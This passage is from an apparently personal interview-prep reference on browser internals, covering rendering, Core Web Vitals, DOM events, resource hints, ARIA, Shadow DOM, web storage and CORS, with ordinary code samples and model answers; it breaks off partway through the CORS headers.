> [!tip] Это справочник
> Учить и повторять — по новым страницам: [[00 Браузер]]. Здесь — полные детали, на которые ведут ссылки «Подробно в справочнике».

# Browser & Web — Interview Prep

> 19 questions | Covers: Browser internals, rendering, storage, security, performance, events

---

## Table of Contents

| # | Topic | Difficulty |
|---|-------|------------|
| 1 | [[#What happens after you type google.com? 🔴\|What happens after you type google.com?]] | 🔴 Hard |
| 2 | [[#script async vs defer 🟡\|script async vs defer]] | 🟡 Medium |
| 3 | [[#Critical rendering path 🔴\|Critical rendering path]] | 🔴 Hard |
| 4 | [[#What is DOM? 🟢\|What is DOM?]] | 🟢 Easy |
| 5 | [[#Core Web Vitals (LCP, FID/INP, CLS) 🔴\|Core Web Vitals]] | 🔴 Hard |
| 6 | [[#DOM vs BOM 🟡\|DOM vs BOM]] | 🟡 Medium |
| 7 | [[#How to optimize a web page? 🔴\|How to optimize a web page?]] | 🔴 Hard |
| 8 | [[#Event propagation vs event bubbling 🟡\|Event propagation vs event bubbling]] | 🟡 Medium |
| 9 | [[#event.target vs event.currentTarget 🟢\|event.target vs event.currentTarget]] | 🟢 Easy |
| 10 | [[#Browser hints (prefetch, preload, preconnect, dns-prefetch) 🟡\|Browser hints]] | 🟡 Medium |
| 11 | [[#ARIA attributes 🟡\|ARIA attributes]] | 🟡 Medium |
| 12 | [[#Shadow DOM 🟡\|Shadow DOM]] | 🟡 Medium |
| 13 | [[#localStorage / sessionStorage / Cookies differences 🟡\|localStorage / sessionStorage / Cookies]] | 🟡 Medium |
| 14 | [[#load vs DOMContentLoaded events 🟡\|load vs DOMContentLoaded events]] | 🟡 Medium |
| 15 | [[#CORS 🔴\|CORS]] | 🔴 Hard |
| 16 | [[#XSS Attacks 🔴\|XSS Attacks]] | 🔴 Hard |
| 17 | [[#Content Security Policy (CSP) 🔴\|Content Security Policy (CSP)]] | 🔴 Hard |
| 18 | [[#Render blocking JS 🔴\|Render blocking JS]] | 🔴 Hard |
| 19 | [[#requestAnimationFrame 🔴\|requestAnimationFrame]] | 🔴 Hard |

---

## What happens after you type google.com? 🔴

> **Difficulty:** Hard | **Category:** Browser internals / Networking

### One-sentence answer
The browser resolves the domain to an IP via DNS, establishes a TCP connection (with TLS handshake for HTTPS), sends an HTTP request, receives a response, and renders the page through the critical rendering path.

### Full answer

#### Step-by-step breakdown

**1. URL parsing**
The browser checks whether the input is a URL or a search query. It identifies the scheme (`https`), host (`google.com`), path, and query params.

**2. HSTS check**
The browser checks its HSTS (HTTP Strict Transport Security) preload list — if google.com is listed, the request is upgraded to HTTPS before it even leaves the browser.

**3. DNS resolution**
- Check browser DNS cache
- Check the OS: static hosts file (`/etc/hosts`, consulted before DNS — not a cache) and the OS resolver cache, if any
- Query configured DNS resolver (typically your ISP or a public resolver like `8.8.8.8`)
- Recursive DNS lookup: root nameserver → TLD nameserver (`.com`) → authoritative nameserver for `google.com`
- Returns an IP address (e.g. `142.250.80.46`)

**4. TCP connection (3-way handshake)**
```
Client → Server:  SYN
Server → Client:  SYN-ACK
Client → Server:  ACK
```

**5. TLS handshake (for HTTPS)**
- Client sends supported cipher suites + TLS version
- Server responds with its SSL certificate
- Client verifies the certificate against trusted CAs
- Session keys are negotiated (asymmetric → symmetric)
- Encrypted channel established

**6. HTTP request**
```http
GET / HTTP/2
Host: www.google.com
Accept: text/html
Accept-Encoding: gzip, br
```

**7. Server response**
Server returns HTML with status `200 OK` + headers (`Content-Type`, `Cache-Control`, etc.)

**8. Browser rendering (Critical Rendering Path)**
- Parse HTML → build DOM
- Parse CSS → build CSSOM
- Combine → Render Tree
- Layout (reflow) → Paint → Composite

**9. Additional requests**
As the parser encounters `<script>`, `<link>`, `<img>` tags, additional requests are made for sub-resources.

> [!tip] Interview answer template
> "I'd walk through this in layers: URL parsing → DNS resolution → TCP + TLS handshake → HTTP request/response → Critical Rendering Path. I'd then offer to dive deeper into any specific layer."

> [!note] Key details to mention
> - DNS caching happens at multiple levels (browser, OS, resolver)
> - Modern browsers use HTTP/2 or HTTP/3 (QUIC) which multiplexes requests
> - The TLS handshake is the main latency source on first connection; session resumption (TLS 1.3) speeds up repeat visits

---

## script async vs defer 🟡

> **Difficulty:** Medium | **Category:** HTML / Performance
> **Reference:** [javascript.info/script-async-defer](https://javascript.info/script-async-defer)

### One-sentence answer
Both `async` and `defer` prevent the script from blocking HTML parsing, but `defer` waits for the DOM to be ready and preserves execution order, while `async` executes as soon as it downloads regardless of DOM state.

### Full answer

By default, when the browser encounters a `<script src="...">` tag it **stops HTML parsing**, downloads the script, executes it, then resumes parsing. This is render-blocking.

#### Comparison table

| Feature | Normal | `defer` | `async` |
|---|---|---|---|
| Blocks HTML parsing | Yes | No | No |
| Download timing | Immediately | Immediately (parallel) | Immediately (parallel) |
| Execution timing | Immediately after download | After HTML parsed, before `DOMContentLoaded` | Immediately after download |
| Execution order | Document order | Document order (preserved) | First-downloaded-first-executed |
| `DOMContentLoaded` waits | — | Yes | No |

#### Visual timeline

```
Normal:
HTML:   ====[pause]====[resume]====
Script:       [download][execute]

defer:
HTML:   ==============================[DOMContentLoaded]
Script: [download............][execute before DCL]

async:
HTML:   ===========[pause][resume]============
Script: [download..][execute]
```

#### Code examples

```html
<!-- Blocks parsing — avoid for large scripts -->
<script src="app.js"></script>

<!-- Deferred: safe for scripts that need the DOM, preserves order -->
<script defer src="main.js"></script>
<script defer src="analytics.js"></script>
<!-- main.js always runs before analytics.js -->

<!-- Async: good for independent scripts (ads, trackers) -->
<script async src="gtag.js"></script>
```

#### When to use which

- **`defer`** — scripts that depend on the DOM or other scripts (your app bundle)
- **`async`** — fully independent scripts (Google Analytics, ad scripts)
- **Neither** — small inline scripts, or scripts at the very bottom of `<body>`

> [!tip] Interview answer template
> "Both prevent blocking, but defer guarantees order and waits for DOM ready — it's like saying 'run after the page is built.' Async is fire-and-forget — good for analytics. I default to defer for app scripts."

> [!warning] Common gotcha
> `async` + `defer` on the same tag: `async` takes precedence in modern browsers. `defer` is ignored.

---

## Critical rendering path 🔴

> **Difficulty:** Hard | **Category:** Browser rendering / Performance
> **Reference:** [web.dev — Understanding the Critical Path](https://web.dev/learn/performance/understanding-the-critical-path)

### One-sentence answer
The Critical Rendering Path (CRP) is the sequence of steps the browser takes to convert HTML, CSS, and JavaScript into pixels on screen — and optimizing it means minimizing the number of render-blocking resources and the bytes required for the first render.

### Full answer

#### The 6 steps

```
1. HTML → DOM
2. CSS → CSSOM
3. DOM + CSSOM → Render Tree
4. Layout (Reflow)
5. Paint
6. Compositing
```

**1. DOM construction**
The browser receives raw HTML bytes, converts them to characters, tokenizes them, and builds the DOM tree. This is incremental — the browser starts building as bytes arrive.

**2. CSSOM construction**
CSS is fully render-blocking — the browser cannot render anything until the entire CSSOM is built (because later rules can override earlier ones). CSS bytes → tokens → CSSOM tree.

**3. Render Tree**
Combines visible DOM nodes with their computed CSSOM styles. Invisible elements (`display: none`, `<head>`) are excluded.

**4. Layout (Reflow)**
Calculates the exact position and size of every element in the viewport. Triggered by geometry changes (width, height, margin, font-size, etc.)

**5. Paint**
Fills in pixels — colors, borders, shadows, text. Happens in layers.

**6. Compositing**
GPU combines painted layers into the final image. Properties like `transform` and `opacity` can be animated here without triggering layout/paint (the "compositor-only" path).

#### What is render-blocking?

- **CSS** is always render-blocking (blocks Render Tree construction)
- **JS** (without `async`/`defer`) is both parser-blocking and render-blocking
- **Fonts** can cause FOIT (Flash of Invisible Text)

#### Optimization strategies

```html
<!-- 1. Inline critical CSS in <head> -->
<style>
  /* above-the-fold styles only */
  body { margin: 0; font-family: sans-serif; }
  .hero { ... }
</style>

<!-- 2. Load non-critical CSS async -->
<link rel="stylesheet" href="non-critical.css" media="print" onload="this.media='all'">

<!-- 3. Defer JS -->
<script defer src="app.js"></script>

<!-- 4. Preload critical resources -->
<link rel="preload" as="font" href="font.woff2" crossorigin>
```

> [!note] Key metrics affected by CRP
> - **FCP** (First Contentful Paint) — first DOM content rendered
> - **LCP** (Largest Contentful Paint) — largest element rendered
> - **TTI** (Time to Interactive) — deprecated: removed from Lighthouse 10; use TBT (lab) and INP (field) instead

> [!tip] Interview answer template
> "The CRP is the browser's pipeline from bytes to pixels: parse HTML into DOM, parse CSS into CSSOM, merge into a Render Tree, then Layout → Paint → Composite. The goal is to minimize render-blocking resources. I'd inline critical CSS, defer JS, and preload key assets."

---

## What is DOM? 🟢

> **Difficulty:** Easy | **Category:** Browser fundamentals

### One-sentence answer
The DOM (Document Object Model) is a programming interface that represents an HTML or XML document as a tree of objects, allowing JavaScript to read and manipulate the page structure, style, and content.

### Full answer

The DOM is created by the browser when it parses HTML. It represents the document as a **node tree** where every element, attribute, and piece of text is a node.

#### DOM tree example

```html
<!DOCTYPE html>
<html>
  <head><title>Page</title></head>
  <body>
    <h1 id="title">Hello</h1>
    <p class="intro">World</p>
  </body>
</html>
```

Becomes:
```
Document
└── html
    ├── head
    │   └── title → "Page"
    └── body
        ├── h1 #title → "Hello"
        └── p .intro → "World"
```

#### Common DOM operations

```javascript
// Selecting
const el = document.getElementById('title');
const all = document.querySelectorAll('.intro');

// Reading / writing
el.textContent = 'Hi there';
el.innerHTML = '<span>Bold</span>';
el.setAttribute('data-id', '42');

// Creating & inserting
const div = document.createElement('div');
div.classList.add('card');
document.body.appendChild(div);

// Removing
el.remove();

// Traversal
el.parentElement;
el.children;          // HTMLCollection of child elements
el.nextElementSibling;
```

> [!tip] Interview answer template
> "The DOM is the browser's live object representation of the HTML document. It's a tree of nodes that JavaScript can query and mutate — changes to the DOM are immediately reflected on screen."

> [!note] DOM is live
> `document.getElementsByClassName()` returns a **live** HTMLCollection — it updates automatically when the DOM changes. `querySelectorAll()` returns a **static** NodeList.

---

## Core Web Vitals (LCP, FID/INP, CLS) 🔴

> **Difficulty:** Hard | **Category:** Performance / UX metrics
> **Reference:** [web.dev/articles/vitals](https://web.dev/articles/vitals)

### One-sentence answer
Core Web Vitals are Google's standardized performance metrics measuring loading (LCP), interactivity (INP), and visual stability (CLS) — they directly influence search ranking and user experience.

### Full answer

#### 1. LCP — Largest Contentful Paint

Measures **loading performance** — the time from page load start to when the largest visible content element (image, video poster, block-level text) is rendered.

| Rating | Threshold |
|---|---|
| Good | ≤ 2.5s |
| Needs improvement | 2.5s – 4.0s |
| Poor | > 4.0s |

**What counts as LCP element:** `<img>`, `<image>` in SVG, `<video>` poster, background-image via CSS, block-level text nodes.

**How to improve LCP:**
- Preload the LCP image: `<link rel="preload" as="image" href="hero.jpg">`
- Use a CDN + fast server response (TTFB)
- Avoid lazy-loading the LCP image
- Use modern image formats (WebP, AVIF)
- Eliminate render-blocking resources

#### 2. INP — Interaction to Next Paint (replaced FID in March 2024)

Measures **responsiveness** — the latency of all user interactions (clicks, taps, keyboard) throughout the page lifecycle. Reports the worst-case interaction (with outliers excluded).

| Rating | Threshold |
|---|---|
| Good | ≤ 200ms |
| Needs improvement | 200ms – 500ms |
| Poor | > 500ms |

**How to improve INP:**
- Break up long tasks (> 50ms) with `scheduler.yield()` or `setTimeout`
- Avoid heavy JS on the main thread during interactions
- Use `content-visibility: auto` to skip off-screen rendering

#### 3. CLS — Cumulative Layout Shift

Measures **visual stability** — how much page content unexpectedly shifts during its lifetime.

**CLS Score formula:**
```
layout shift score = impact fraction × distance fraction
```
CLS is the **largest session window** of shift scores (not the sum over the whole page lifetime, since 2021): a window groups shifts less than 1 s apart, capped at 5 s total. Shifts within 500 ms of user input (`hadRecentInput`) are excluded.

| Rating | Threshold |
|---|---|
| Good | ≤ 0.1 |
| Needs improvement | 0.1 – 0.25 |
| Poor | > 0.25 |

**How to improve CLS:**
- Always set `width` and `height` on images and videos
- Never insert content above existing content dynamically
- Use `transform` animations instead of top/left
- Reserve space for ads and embeds

```html
<!-- Good: explicit dimensions prevent layout shift -->
<img src="hero.jpg" width="800" height="600" alt="Hero">

<!-- Good: aspect-ratio as a fallback approach -->
<style>
  .img-container {
    aspect-ratio: 16 / 9;
  }
</style>
```

> [!tip] Interview answer template
> "Core Web Vitals are three user-centric metrics Google uses for both ranking and performance monitoring. LCP measures how fast the main content loads (target ≤ 2.5s), INP measures how quickly the page responds to interactions (target ≤ 200ms), and CLS measures visual stability (target ≤ 0.1). I'd use Lighthouse or PageSpeed Insights to diagnose issues."

> [!note] FID → INP
> FID (First Input Delay) was retired in March 2024 and replaced by INP. FID only measured the delay of the *first* interaction; INP covers *all* interactions across the page lifecycle.

---

## DOM vs BOM 🟡

> **Difficulty:** Medium | **Category:** Browser fundamentals

### One-sentence answer
The DOM (Document Object Model) represents the HTML document as a tree of nodes, while the BOM (Browser Object Model) represents the browser environment itself — providing access to the window, history, navigator, location, and screen.

### Full answer

#### DOM — Document Object Model
- Defined by W3C/WHATWG standards
- Root object: `document`
- Represents the HTML/XML content
- Provides methods to manipulate elements, attributes, styles, events

#### BOM — Browser Object Model
- Historically not standardized; today most of it (`window`, `location`, `history`, `navigator`) is specified in the HTML Standard, though "BOM" itself is an informal term
- Root object: `window` (the global object in browsers)
- Represents everything *outside* the document

```javascript
// BOM examples
window.innerWidth;          // viewport width
window.location.href;       // current URL
window.location.assign('https://example.com');
window.history.back();
window.history.pushState({}, '', '/new-path');
navigator.userAgent;        // browser info
navigator.language;         // user locale
navigator.onLine;           // network status
screen.width;               // screen resolution
window.alert('Hello');
window.setTimeout(() => {}, 1000);
window.localStorage;        // storage (technically BOM)
```

```javascript
// DOM examples
document.querySelector('h1');
document.createElement('div');
document.title = 'New Title';
document.cookie;
```

#### Relationship

```
window (BOM root / global)
├── document  ← this is the DOM
├── location
├── history
├── navigator
├── screen
└── localStorage / sessionStorage
```

> [!tip] Interview answer template
> "DOM is the API for the document's content — the tree of HTML elements. BOM is everything else the browser exposes: window, location, history, navigator. The `window` object is the BOM root and also the global scope in browsers."

---

## How to optimize a web page? 🔴

> **Difficulty:** Hard | **Category:** Performance

### One-sentence answer
Web page optimization covers four dimensions: reducing payload size, eliminating render-blocking, minimizing network round-trips, and deferring non-critical work.

### Full answer

#### 1. Network & Transfer

```html
<!-- Compression — enable Gzip or Brotli on the server -->
Content-Encoding: br

<!-- HTTP/2 — multiplexing, header compression (server push is removed from Chrome — use 103 Early Hints / preload) -->

<!-- CDN — serve assets from edge locations closer to users -->

<!-- Resource hints -->
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="dns-prefetch" href="https://cdn.example.com">
<link rel="preload" as="image" href="hero.webp">
```

#### 2. Images

```html
<!-- Modern formats -->
<picture>
  <source srcset="hero.avif" type="image/avif">
  <source srcset="hero.webp" type="image/webp">
  <img src="hero.jpg" alt="Hero" width="800" height="600" loading="lazy">
</picture>

<!-- Lazy load below-the-fold images -->
<img src="photo.jpg" loading="lazy" alt="...">

<!-- Responsive images -->
<img srcset="small.jpg 480w, large.jpg 1080w" sizes="(max-width: 600px) 480px, 1080px" src="large.jpg" alt="...">
```

#### 3. JavaScript

```javascript
// Code splitting (webpack/Vite)
const HeavyComponent = React.lazy(() => import('./HeavyComponent'));

// Tree shaking — import only what you use
import { debounce } from 'lodash-es'; // NOT: import _ from 'lodash'

// Avoid long tasks — yield to browser
async function processItems(items) {
  for (const item of items) {
    process(item);
    if (needsYield()) await scheduler.yield(); // or setTimeout(0)
  }
}
```

#### 4. CSS

```css
/* Avoid expensive selectors */
/* Bad: */  div > * + * > span { }
/* Good: */ .card-title { }

/* Use CSS containment */
.widget { contain: layout style; }

/* Use will-change sparingly */
.animated { will-change: transform; }
```

#### 5. Rendering

```javascript
// Batch DOM reads/writes to avoid layout thrashing
// Bad:
elements.forEach(el => {
  el.style.width = el.offsetWidth + 10 + 'px'; // read-write in loop
});

// Good: read all, then write all
const widths = elements.map(el => el.offsetWidth);
elements.forEach((el, i) => {
  el.style.width = widths[i] + 10 + 'px';
});
```

#### 6. Caching

```http
# Long-lived cache for hashed assets
Cache-Control: public, max-age=31536000, immutable

# Revalidation for HTML
Cache-Control: no-cache
ETag: "abc123"
```

> [!tip] Interview answer template
> "I'd organize optimization into: 1) Network — compression, CDN, HTTP/2, resource hints; 2) Assets — modern image formats, lazy loading, code splitting; 3) Rendering — eliminate render-blocking, batch DOM ops; 4) Caching — long-lived cache for hashed assets. Then I'd measure with Lighthouse / Web Vitals before and after."

---

## Event propagation vs event bubbling 🟡

> **Difficulty:** Medium | **Category:** DOM / Events
> **Reference:** [javascript.info/bubbling-and-capturing](https://javascript.info/bubbling-and-capturing)

### One-sentence answer
Event propagation is the full lifecycle of how events travel through the DOM — it has three phases: capture (top-down), target, and bubble (bottom-up); event bubbling is the most common phase where the event travels from the target up to the root.

### Full answer

#### The 3 phases

```
CAPTURE phase (top-down):
  document → html → body → div → button

TARGET phase:
  button  ← event originates here

BUBBLE phase (bottom-up):
  button → div → body → html → document
```

Most event handlers are registered on the **bubble phase** by default.

#### Code examples

```javascript
const outer = document.querySelector('.outer');
const inner = document.querySelector('.inner');

// Bubble phase (default — 3rd argument false or omitted)
outer.addEventListener('click', () => console.log('outer bubble'));
inner.addEventListener('click', () => console.log('inner bubble'));
// Click inner → logs: "inner bubble", "outer bubble"

// Capture phase (3rd argument = true)
outer.addEventListener('click', () => console.log('outer capture'), true);
// Click inner → logs: "outer capture", "inner bubble", "outer bubble"
```

#### Stopping propagation

```javascript
inner.addEventListener('click', (e) => {
  e.stopPropagation();     // stops bubbling (and capturing) upward
  e.stopImmediatePropagation(); // also prevents other listeners on same element
});
```

#### Event delegation (practical use of bubbling)

```javascript
// Instead of attaching listeners to every <li>:
document.querySelector('ul').addEventListener('click', (e) => {
  if (e.target.tagName === 'LI') {
    console.log('Clicked:', e.target.textContent);
  }
});
```

> [!tip] Interview answer template
> "Propagation is the whole journey — capture comes down from the root, then the target fires, then the event bubbles back up. Bubbling is the bottom-up phase. The practical payoff is event delegation: attach one listener to a parent instead of many listeners to children."

> [!note] Not all events bubble
> `focus`, `blur`, `load`, `unload`, `scroll` (on elements) do not bubble. Use `focusin`/`focusout` as bubbling alternatives to `focus`/`blur`.

---

## event.target vs event.currentTarget 🟢

> **Difficulty:** Easy | **Category:** DOM / Events

### One-sentence answer
`event.target` is the element that originally triggered the event (the actual clicked element), while `event.currentTarget` is the element the event listener is currently attached to.

### Full answer

```html
<div class="parent">
  <button class="child">Click me</button>
</div>
```

```javascript
document.querySelector('.parent').addEventListener('click', (e) => {
  console.log(e.target);         // <button class="child"> — where click happened
  console.log(e.currentTarget);  // <div class="parent">  — where listener lives
});
```

#### Event delegation pattern

```javascript
document.querySelector('#list').addEventListener('click', (e) => {
  // e.currentTarget is always #list
  // e.target is whichever <li> (or child of li) was clicked

  const item = e.target.closest('li'); // handles clicks on child elements
  if (!item) return;
  item.classList.toggle('selected');
});
```

#### `this` inside handler

```javascript
// In a regular function, `this` === currentTarget
parent.addEventListener('click', function(e) {
  console.log(this === e.currentTarget); // true
  console.log(this === e.target);        // only true if clicked directly on parent
});
```

> [!tip] Interview answer template
> "`target` is where the event started — the deepest element clicked. `currentTarget` is where the listener lives. They're the same only if you click directly on the element with the listener."

---

## Browser hints (prefetch, preload, preconnect, dns-prefetch) 🟡

> **Difficulty:** Medium | **Category:** Performance / HTML

### One-sentence answer
Resource hints are HTML link tags that tell the browser to speculatively perform network operations (DNS lookups, TCP connections, or asset downloads) before the resources are actually needed, reducing latency.

### Full answer

#### Overview table

| Hint | What it does | When to use |
|---|---|---|
| `dns-prefetch` | Resolves DNS for a domain | Third-party domains you'll use soon |
| `preconnect` | DNS + TCP + TLS handshake | Critical third-party origins |
| `preload` | Fetches a specific resource, high priority | Critical resources for current page |
| `prefetch` | Fetches a resource, low priority (idle time) | Resources for the *next* page/navigation |

#### Code examples

```html
<head>
  <!-- dns-prefetch: only resolves DNS (~20ms saving) -->
  <link rel="dns-prefetch" href="https://cdn.example.com">

  <!-- preconnect: full connection setup (~100-300ms saving) -->
  <!-- Use for at most 3-4 origins — each connection has overhead -->
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>

  <!-- preload: fetches at high priority, must be used on current page -->
  <link rel="preload" as="font" href="/fonts/inter.woff2" type="font/woff2" crossorigin>
  <link rel="preload" as="image" href="/hero.webp">
  <link rel="preload" as="script" href="/app.js">
  <link rel="preload" as="style" href="/critical.css">

  <!-- prefetch: downloads at idle time for future navigation -->
  <link rel="prefetch" href="/about.html">
  <link rel="prefetch" as="script" href="/dashboard-bundle.js">
</head>
```

> [!warning] Preload vs Prefetch
> Preloading a resource you don't use on the current page wastes bandwidth and may even hurt performance (browser warning: "unused preload"). Prefetch is for *future* pages.

> [!tip] Interview answer template
> "Resource hints are a spectrum from lightest to heaviest: dns-prefetch just resolves DNS, preconnect also opens the TCP/TLS connection, preload fetches a specific resource you need *now* at high priority, and prefetch downloads at idle for the *next* page. I use preconnect for critical third-party origins like fonts, and preload for the LCP image."

---

## ARIA attributes 🟡

> **Difficulty:** Medium | **Category:** Accessibility

### One-sentence answer
ARIA (Accessible Rich Internet Applications) attributes are HTML attributes that provide semantic meaning to screen readers and assistive technologies when native HTML semantics are insufficient.

### Full answer

ARIA adds three types of information:
- **Roles** — what an element *is* (`role="dialog"`, `role="tablist"`)
- **Properties** — characteristics of an element (`aria-label`, `aria-required`)
- **States** — dynamic conditions (`aria-expanded`, `aria-disabled`, `aria-checked`)

#### Key ARIA attributes

```html
<!-- aria-label: provides an accessible name when no visible label exists -->
<button aria-label="Close dialog">✕</button>

<!-- aria-labelledby: points to another element as the label -->
<h2 id="modal-title">Confirm Delete</h2>
<dialog aria-labelledby="modal-title">...</dialog>

<!-- aria-describedby: provides additional description -->
<input id="email" aria-describedby="email-hint">
<span id="email-hint">We'll never share your email.</span>

<!-- aria-hidden: hides decorative elements from screen readers -->
<span aria-hidden="true">🎉</span>

<!-- aria-expanded: toggle state for accordions/dropdowns -->
<button aria-expanded="false" aria-controls="menu">Menu</button>
<ul id="menu" hidden>...</ul>

<!-- aria-live: announces dynamic content updates -->
<div aria-live="polite" aria-atomic="true">
  <!-- Content inserted here is announced by screen reader -->
</div>

<!-- role + aria-checked for custom checkbox -->
<div role="checkbox" aria-checked="false" tabindex="0">
  Custom checkbox
</div>
```

#### ARIA landmark roles

```html
<header role="banner">
<nav role="navigation">
<main role="main">
<aside role="complementary">
<footer role="contentinfo">
<form role="search">
```

> [!note] First rule of ARIA
> "Don't use ARIA if you can use native HTML." `<button>` is better than `<div role="button">`. Native elements have built-in keyboard support and semantics.

> [!tip] Interview answer template
> "ARIA adds semantic meaning for screen readers — roles describe what an element is, properties describe its characteristics, and states describe dynamic conditions. The golden rule is to prefer native HTML first and use ARIA only to fill gaps — like custom components or dynamic regions."

---

## Shadow DOM 🟡

> **Difficulty:** Medium | **Category:** Web Components
> **Reference:** [javascript.info/shadow-dom](https://javascript.info/shadow-dom)

### One-sentence answer
Shadow DOM is a browser API that attaches an isolated, encapsulated DOM tree to an element — styles and scripts inside the shadow tree do not leak out, and outside styles do not penetrate in.

### Full answer

Shadow DOM provides **style and DOM encapsulation** — it's the foundation of Web Components.

#### Key concepts

- **Shadow host** — the regular DOM element that hosts the shadow tree
- **Shadow root** — the root of the shadow tree
- **Shadow tree** — the isolated DOM inside
- **Slot** — a placeholder in shadow DOM that receives "light DOM" children

#### Code example

```javascript
// Create shadow root
const host = document.querySelector('.my-widget');
const shadow = host.attachShadow({ mode: 'open' }); // or 'closed'

shadow.innerHTML = `
  <style>
    /* These styles are SCOPED — they don't affect the outer page */
    :host {
      display: block;
      border: 1px solid #ccc;
    }
    p { color: red; }       /* Only affects <p> inside this shadow tree */
  </style>
  <p>I am encapsulated!</p>
  <slot></slot>             <!-- Light DOM children go here -->
`;
```

```html
<my-widget>
  <span>This goes into the slot</span>
</my-widget>
```

#### `open` vs `closed` mode

```javascript
// open: shadow root accessible via element.shadowRoot
const shadow = el.attachShadow({ mode: 'open' });
el.shadowRoot; // ShadowRoot {...}

// closed: not accessible from outside
const shadow = el.attachShadow({ mode: 'closed' });
el.shadowRoot; // null
```

#### CSS custom properties pierce the shadow boundary

```css
/* Outer page can set custom properties that shadow DOM reads */
my-widget {
  --widget-color: blue;
}

/* Inside shadow DOM */
:host { color: var(--widget-color, black); }
```

> [!tip] Interview answer template
> "Shadow DOM gives you a truly encapsulated subtree — styles don't leak in or out. It's what powers web components like `<video>` and `<input type='range'>` which have complex internal markup that you can't accidentally style. You attach it with `attachShadow({ mode: 'open' })` and use `<slot>` to accept external children."

---

## localStorage / sessionStorage / Cookies differences 🟡

> **Difficulty:** Medium | **Category:** Browser storage

### One-sentence answer
localStorage persists indefinitely across sessions, sessionStorage lives only for the current tab session, and cookies are sent with every HTTP request and support server-side access with expiry and security flags.

### Full answer

#### Comparison table

| Feature | localStorage | sessionStorage | Cookies |
|---|---|---|---|
| Capacity | ~5–10 MB | ~5–10 MB | ~4 KB |
| Persistence | Until explicitly cleared | Until tab/window closes | Until expiry / session |
| Scope | Origin (protocol + host + port) | Origin + tab | Domain + path |
| Sent with HTTP requests | No | No | Yes (automatically) |
| Accessible via JS | Yes | Yes | Yes (unless `HttpOnly`) |
| Server access | No | No | Yes |
| API | `setItem` / `getItem` | `setItem` / `getItem` | `document.cookie` |

#### Code examples

```javascript
// localStorage
localStorage.setItem('theme', 'dark');
const theme = localStorage.getItem('theme'); // 'dark'
localStorage.removeItem('theme');
localStorage.clear();

// sessionStorage — identical API, different scope
sessionStorage.setItem('draft', JSON.stringify({ title: 'Hello' }));
const draft = JSON.parse(sessionStorage.getItem('draft'));

// Cookies (client-side)
document.cookie = 'username=john; max-age=86400; path=/; SameSite=Lax';
// Reading all cookies:
console.log(document.cookie); // 'username=john; theme=dark'

// Cookie flags:
// HttpOnly — not accessible via JS (XSS protection)
// Secure   — only sent over HTTPS
// SameSite — controls cross-site sending (Strict | Lax | None)
// Max-Age  — seconds until expiry
```

#### When to use what

- **localStorage** — user preferences, cached API responses (non-sensitive)
- **sessionStorage** — temporary form state, wizard step data
- **Cookies** — authentication tokens (with `HttpOnly; Secure; SameSite=Strict`), CSRF tokens, server-side session IDs

> [!warning] Security
> Never store sensitive data (passwords, auth tokens) in localStorage/sessionStorage — they're accessible by any JS on the page (XSS risk). Auth tokens should go in `HttpOnly` cookies.

> [!tip] Interview answer template
> "The key differences are persistence and HTTP visibility. localStorage survives browser restarts; sessionStorage dies with the tab; cookies are sent with every request so the server can read them. For auth, I use HttpOnly cookies — they can't be accessed by JS, which protects against XSS."

---

## load vs DOMContentLoaded events 🟡

> **Difficulty:** Medium | **Category:** Browser / Events
> **Reference:** [javascript.info/onload-ondomcontentloaded](https://javascript.info/onload-ondomcontentloaded)

### One-sentence answer
`DOMContentLoaded` fires when the HTML is fully parsed and the DOM is ready, before images and stylesheets finish loading; `load` fires only when everything on the page — including all images, stylesheets, and sub-resources — has finished loading.

### Full answer

#### Timeline

```
HTML parsed → DOMContentLoaded fires
                    ↓
Images, CSS, fonts, iframes finish loading → load fires
```

#### Code examples

```javascript
// DOMContentLoaded — DOM is ready, safe to query elements
document.addEventListener('DOMContentLoaded', () => {
  const btn = document.querySelector('#submit');
  btn.addEventListener('click', handleSubmit);
  // Images might still be loading here
});

// load — everything is fully loaded
window.addEventListener('load', () => {
  const img = document.querySelector('img');
  console.log(img.naturalWidth); // reliable now — image fully loaded
  hideLoadingSpinner();
});

// Individual resource load
const img = new Image();
img.onload = () => console.log('Image loaded:', img.naturalWidth);
img.onerror = () => console.error('Image failed to load');
img.src = '/photo.jpg';
```

#### Practical guidance

| Use case | Event |
|---|---|
| Initializing JS that queries DOM elements | `DOMContentLoaded` |
| Measuring image dimensions | `load` |
| Showing page (avoiding FOUC) | `load` (or CSS-based) |
| Analytics: track fully loaded page | `load` |
| Most app initialization | `DOMContentLoaded` (faster) |

> [!note] `defer` scripts and DOMContentLoaded
> Scripts with `defer` execute *before* `DOMContentLoaded` fires — so placing deferred scripts is equivalent to listening to `DOMContentLoaded`.

> [!tip] Interview answer template
> "DOMContentLoaded fires as soon as the HTML is parsed and the DOM tree is built — images may still be loading. `load` fires when absolutely everything is done. I use DOMContentLoaded for almost all initialization because it's faster, and `load` only when I need image dimensions or full resource availability."

---

## CORS 🔴

> **Difficulty:** Hard | **Category:** Browser security / HTTP
> **Reference:** [web.dev — Cross-Origin Resource Sharing](https://web.dev/articles/cross-origin-resource-sharing)

### One-sentence answer
CORS (Cross-Origin Resource Sharing) is a browser security mechanism that uses HTTP headers to control whether a web page can make requests to a different origin than the one that served the page.

### Full answer

#### Same-origin policy

The browser blocks cross-origin requests by default. An "origin" is the combination of:
```
protocol + host + port
https://example.com:443  ≠  http://example.com:443
                         ≠  https://api.example.com:443
                         ≠  https://example.com:8080
```

#### Simple vs Preflighted requests

**Simple request** (no preflight needed):
- Methods: `GET`, `POST`, `HEAD`
- Only safe headers: `Accept`, `Content-Type` (with `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`)

**Preflighted request** (triggers OPTIONS request first):
- Methods: `PUT`, `DELETE`, `PATCH`
- Custom headers: `Authorization`, `Content-Type: application/json`

```
Preflight:
OPTIONS /api/data HTTP/1.1
Origin: https://app.com
Access-Control-Request-Method: POST
Access-Control-Request-Headers: Content-Type, Authorization

Server response:
Access-Control-Allow-Origin: https://app.com
Access-Control-Allow-Methods: GET, POST, PUT
Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Max-Age: 86400    ← cache preflight result
```

#### CORS headers

```http
# Wildcard — allows any origin (no credentials)
Access-Control-Allow-Origin: *

# Specific origin — required for credentialed requests
Access-Control-Allow-Origin: https://app.com
Access-Control-Allow-Credentials: true   ← allows cookies/auth headers

# Other headers
Access-Control-Allow-Methods: GET, POST, PUT, DELETE
